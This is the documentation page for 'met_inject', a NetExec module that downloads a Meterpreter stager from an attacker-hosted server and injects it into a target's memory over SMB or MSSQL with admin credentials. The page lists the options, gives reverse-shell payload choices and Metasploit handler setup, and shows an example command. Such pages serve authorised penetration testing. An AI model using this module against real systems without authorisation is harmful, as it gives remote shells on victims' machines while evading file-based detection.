# met_inject

`Admin-tier` · protocols: `smb`, `mssql` · category: Privilege Escalation

Downloads the Meterpreter stager and injects it into memory

- **Phase:** `execution`
- **Requires:** admin-cred, metasploit-listener
- **Produces:** shell

## Opsec

Downloads and injects a Meterpreter stager; high AV/EDR detection risk.

## Notes

Gets a Meterpreter session without dropping a file to disk.

## Module options

```text
SRVHOST     IP hosting of the stager server
SRVPORT     Stager port
RAND        Random string given by metasploit (if using web_delivery)
SSL         Stager server use https or http (default: https)

This module is compatable with --obfs, --force-ps32 (PowerShell execution options)

multi/handler method that don't require RAND:
    Set LHOST and LPORT (called SRVHOST and SRVPORT in nxc module options)
    Set payload to one of the following (non-exhaustive list):
        windows/x64/powershell_reverse_tcp
        windows/x64/powershell_reverse_tcp_ssl
Web Delivery Method (exploit/multi/script/web_delivery):
    Set SRVHOST and SRVPORT
    Set target 2 (PSH)
    Set payload to what you want (windows/meterpreter/reverse_https, etc)
        check compatabile payloads with `show payloads`
    Optional: SET URIPATH {custom}
    After running, copy the end of the URL printed (e.g. M5LemwmDHV) and set RAND to that, or whatever you set URIPATH to
```

## Example

```bash
nxc smb <target> -u user -p pass -M met_inject
```

Source: `nxc/modules/met_inject.py` (76 lines)